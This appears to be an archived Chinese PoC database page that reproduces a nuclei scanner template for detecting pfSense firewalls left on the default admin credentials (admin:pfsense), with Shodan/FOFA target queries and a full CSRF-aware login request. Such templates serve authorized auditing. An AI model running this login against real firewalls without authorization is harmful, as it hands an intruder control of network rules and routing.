---
title: 'pfsense-default-login: pfSense - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: netgate
product: pfSense
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pfsense-default-login.yaml
biupoc_url: https://poc.biu.life/ti/eA56hCNwvXQWUYthCeMWLHEq4-3U48drsQLgRVY8rrXAHSDlKzEnHtdTqUdnsj-561qsG4yN8Jeqog6ukyA5Fy3c_C0Bd0bgOOW2
references:
- https://pentest-tools.com/vulnerabilities-exploits/pfsense-default-admin-credentials_29079
- https://docs.netgate.com/pfsense/en/latest/usermanager/defaults.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/pfsense-default-login.yaml
- https://github.com/pfsense/docs/blob/master/source/usermanager/pfsense-default-username-and-password.rst
- https://www.servethehome.com/pfsense-plus-24-03-released-netgate-silicom-intel-qat-with-a-big-default-password-update/
- https://router-network.com/pfsense-router-login
- https://www.passwarden.com/help/use-cases/pfsense-default-password
- https://forum.netgate.com/topic/123824/ssh-login-using-default-user-admin
- https://superuser.com/questions/625346/reset-pfsense-web-interface-password-through-main-console
- https://helpdesk.sherweb.com/en-US/knowledge-base/articles/KA-04220
---

# pfsense-default-login: pfSense - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eA56hCNwvXQWUYthCeMWLHEq4-3U48drsQLgRVY8rrXAHSDlKzEnHtdTqUdnsj-561qsG4yN8Jeqog6ukyA5Fy3c_C0Bd0bgOOW2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pfSense
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected pfSense firewall was found using default administrator credentials (admin:pfsense). An attacker could have gained full administrative access to manage firewall rules, routing, and network configuration.

## PoC

```yaml
id: pfsense-default-login

info:
  name: pfSense - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected pfSense firewall was found using default administrator credentials (admin:pfsense). An attacker could have gained full administrative access to manage firewall rules, routing, and network configuration.
  reference:
    - https://docs.netgate.com/pfsense/en/latest/
  metadata:
    verified: true
    max-request: 2
    vendor: netgate
    product: pfsense
    shodan-query: 'http.title:"pfSense"'
    fofa-query: 'title="pfSense"'
  tags: default-login,pfsense,firewall,network

variables:
  username: "admin"
  password: "pfsense"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /index.php HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "pfSense", "__csrf_magic")'
        condition: and

    extractors:
      - type: regex
        name: csrf
        part: body
        group: 1
        internal: true
        regex:
          - 'var csrfMagicToken = "([^"]+)"'

      - type: regex
        name: phpsessid
        part: header
        group: 1
        internal: true
        regex:
          - 'Set-Cookie: (PHPSESSID=[^;]+)'

  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Accept: text/html
        Cookie: {{phpsessid}}

        __csrf_magic={{csrf}}&usernamefld={{username}}&passwordfld={{password}}&login=Sign+In

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - 'contains(to_lower(header), "location: /")'
          - '!contains(to_lower(header), "index.php")'
        condition: and
# digest: 490a0046304402203c6788f7e0f27e9c5063a34bd5ec3af36f08ccbc7d6fe455a0461cdaafa3001d022004c636359d81ac9f1114e6484471a949523277acaf0b6abefb3694081151129d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_pfsense-default-login-pfsense-default-admin-credentials.yaml`](../../pocs/2026/2026_pfsense-default-login-pfsense-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pfsense-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/pfsense-default-admin-credentials_29079
- https://docs.netgate.com/pfsense/en/latest/usermanager/defaults.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/pfsense-default-login.yaml
- https://github.com/pfsense/docs/blob/master/source/usermanager/pfsense-default-username-and-password.rst
- https://www.servethehome.com/pfsense-plus-24-03-released-netgate-silicom-intel-qat-with-a-big-default-password-update/
- https://router-network.com/pfsense-router-login
- https://www.passwarden.com/help/use-cases/pfsense-default-password
- https://forum.netgate.com/topic/123824/ssh-login-using-default-user-admin
- https://superuser.com/questions/625346/reset-pfsense-web-interface-password-through-main-console
- https://helpdesk.sherweb.com/en-US/knowledge-base/articles/KA-04220
